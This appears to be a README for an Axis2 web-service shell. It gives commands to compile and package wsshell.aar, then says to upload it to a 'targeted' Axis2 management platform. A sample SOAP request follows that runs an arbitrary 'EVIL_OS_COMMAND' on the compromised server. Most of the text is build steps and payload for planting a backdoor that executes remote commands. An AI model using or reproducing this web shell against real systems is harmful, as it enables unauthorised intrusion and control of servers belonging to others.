**Axis2 WS Shell**

Compilation & Packaging:
>`mkdir tmp`

>`javac wsshell.java -d /tmp`

>`cp -R META-INF/ tmp/`

>`cd tmp`

>`jar cvf wsshell.aar .`


Usage:
1. Upload as Axis2 webservice wsshell.aar in the targeted web service management platform
2. Invoke the web service method with desired OS command using any SOAP client:
```
POST http://xxx/services/wsshell.wsshellHttpSoap11Endpoint/ HTTP/1.0
SOAPAction: "urn:execute"
Content-Type: text/xml

<SOAP-ENV:Envelope xmlns:SOAP-ENV="http://schemas.xmlsoap.org/soap/envelope/" xmlns:soap="http://schemas.xmlsoap.org/wsdl/soap/"  xmlns:xsd="http://www.w3.org/1999/XMLSchema"  xmlns:xsi="http://www.w3.org/1999/XMLSchema-instance"  xmlns:m0="http://tempuri.org/"  xmlns:SOAP-ENC="http://schemas.xmlsoap.org/soap/encoding/" xmlns:urn="http://ws.apache.org/axis2">
     <SOAP-ENV:Header/>
     <SOAP-ENV:Body>
        <urn:execute>
           <urn:args0>EVIL_OS_COMMAND</urn:args0>
        </urn:execute>
     </SOAP-ENV:Body>
</SOAP-ENV:Envelope>
```